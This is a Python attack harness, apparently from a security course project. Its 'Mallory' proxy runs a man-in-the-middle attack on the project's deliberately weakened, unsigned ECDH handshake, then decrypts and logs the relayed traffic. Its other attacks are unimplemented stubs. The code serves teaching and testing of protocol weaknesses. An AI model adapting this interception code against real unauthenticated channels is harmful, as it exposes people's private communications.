"""Attack harness. A1: unsigned-handshake MITM proxy.

Mallory listens on MALLORY_PORT pretending to be the server. For each
member connection she opens her own connection to the real server and
performs TWO independent (unsigned) ECDH handshakes -- one with the
member (where she poses as "server", forwarding the server's real,
legitimate certificate but substituting her own ephemeral Y) and one
with the real server (where she poses as the member, forwarding the
member's real certificate but substituting her own ephemeral X).
Because nothing signs the ephemeral values in weak mode, neither side
can tell the Y/X it received didn't truly come from its peer's
certified key, so Mallory ends up holding both channel keys and can
read (but, thanks to request signatures, never forge) everything.
"""
import argparse
import json
import socket
import threading

from .channel import SecureChannel, SecureChannelError, derive_directional_keys
from .config import HOST, MALLORY_PORT, SERVER_PORT, validate_group, WEAKNESS_NAMES
from .framing import ProtocolError, recv_frame, recv_json, send_frame, send_json
from .keys import generate_p256_keypair, public_key_from_point_hex, public_point_hex
from .logging_utils import get_logger

from cryptography.hazmat.primitives.asymmetric import ec


def _relay(src_sock, dst_sock, src_channel, dst_channel, label, log):
    try:
        while True:
            frame = recv_frame(src_sock)
            if not frame:
                log.info("%s: connection closed", label)
                return
            try:
                plaintext = src_channel.decrypt(frame)
            except SecureChannelError as exc:
                log.warning("%s: failed to decrypt intercepted frame: %s", label, exc)
                return
            msg = json.loads(plaintext.decode("utf-8"))
            log.info("%s: %s", label, msg)
            out = dst_channel.encrypt(json.dumps(msg, separators=(",", ":")).encode("utf-8"))
            send_frame(dst_sock, out)
    except (ProtocolError, ConnectionError, OSError) as exc:
        log.warning("%s: relay ended (%s)", label, exc)


def handle_a1_connection(member_conn, addr, server_host, server_port, log):
    server_sock = None
    try:
        first = recv_json(member_conn)
        if not isinstance(first, dict) or "cert" not in first or "X" not in first:
            log.warning("A1: malformed initial message from %s", addr)
            return
        member_cert = first["cert"]
        X1_hex = first["X"]
        member_name = member_cert.get("name", "?")
        log.info("A1: intercepted handshake start from %s (%s)", member_name, addr)

        server_sock = socket.create_connection((server_host, server_port))
        privA = generate_p256_keypair()
        XA_hex = public_point_hex(privA.public_key())
        # Forward the member's REAL certificate, but with Mallory's own X.
        send_json(server_sock, {"cert": member_cert, "X": XA_hex})

        server_reply = recv_json(server_sock)
        server_cert = server_reply["cert"]
        Y_server_hex = server_reply["Y"]

        privB = generate_p256_keypair()
        YB_hex = public_point_hex(privB.public_key())
        # Forward the server's REAL certificate, but with Mallory's own Y.
        send_json(member_conn, {"cert": server_cert, "Y": YB_hex})

        recv_json(member_conn)       # member's (absent) signature, weak mode: ignored
        send_json(server_sock, {})   # no signature forwarded either: weak mode

        secret_toward_server = privA.exchange(ec.ECDH(), public_key_from_point_hex(Y_server_hex))
        m2s_A, s2m_A = derive_directional_keys(secret_toward_server, member_name, XA_hex, Y_server_hex)
        channel_to_server = SecureChannel(send_key=m2s_A, receive_key=s2m_A)

        secret_toward_member = privB.exchange(ec.ECDH(), public_key_from_point_hex(X1_hex))
        m2s_B, s2m_B = derive_directional_keys(secret_toward_member, member_name, X1_hex, YB_hex)
        channel_to_member = SecureChannel(send_key=s2m_B, receive_key=m2s_B)

        log.info("A1: two live channels established (%s<->mallory<->server); relaying + logging", member_name)

        t1 = threading.Thread(target=_relay, args=(
            member_conn, server_sock, channel_to_member, channel_to_server,
            f"{member_name}->server", log), daemon=True)
        t2 = threading.Thread(target=_relay, args=(
            server_sock, member_conn, channel_to_server, channel_to_member,
            f"server->{member_name}", log), daemon=True)
        t1.start(); t2.start()
        t1.join(); t2.join()

    except (ProtocolError, ConnectionError, OSError, KeyError) as exc:
        log.warning("A1: attack connection with %s failed: %s", addr, exc)
    finally:
        member_conn.close()
        if server_sock:
            server_sock.close()


def run_a1(host, port, server_host, server_port, log):
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as listener:
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener.bind((host, port))
        listener.listen()
        log.info("mallory (A1 proxy) listening on %s:%d", host, port)
        while True:
            conn, addr = listener.accept()
            threading.Thread(target=handle_a1_connection,
                             args=(conn, addr, server_host, server_port, log), daemon=True).start()


def main():
    parser = argparse.ArgumentParser(description="Treasury attack harness")
    parser.add_argument("--attack", required=True, choices=["A1", "A2", "A3", "A4", "A5", "A6", "A7"])
    parser.add_argument("--weak", required=True, choices=sorted(WEAKNESS_NAMES))
    parser.add_argument("--host", default=HOST)
    parser.add_argument("--port", type=int, default=MALLORY_PORT)
    parser.add_argument("--server-host", default=HOST)
    parser.add_argument("--server-port", type=int, default=SERVER_PORT)
    args = parser.parse_args()
    validate_group()
    log = get_logger("mallory")
    log.info("selected %s using weakness %s", args.attack, args.weak)

    if args.attack == "A1":
        if args.weak != "unsigned-handshake":
            parser.error("A1 requires --weak unsigned-handshake")
        run_a1(args.host, args.port, args.server_host, args.server_port, log)
    else:
        log.info("TODO: attack %s is not implemented yet (Milestone 2/3 or a different bonus attack)", args.attack)


if __name__ == "__main__":
    main()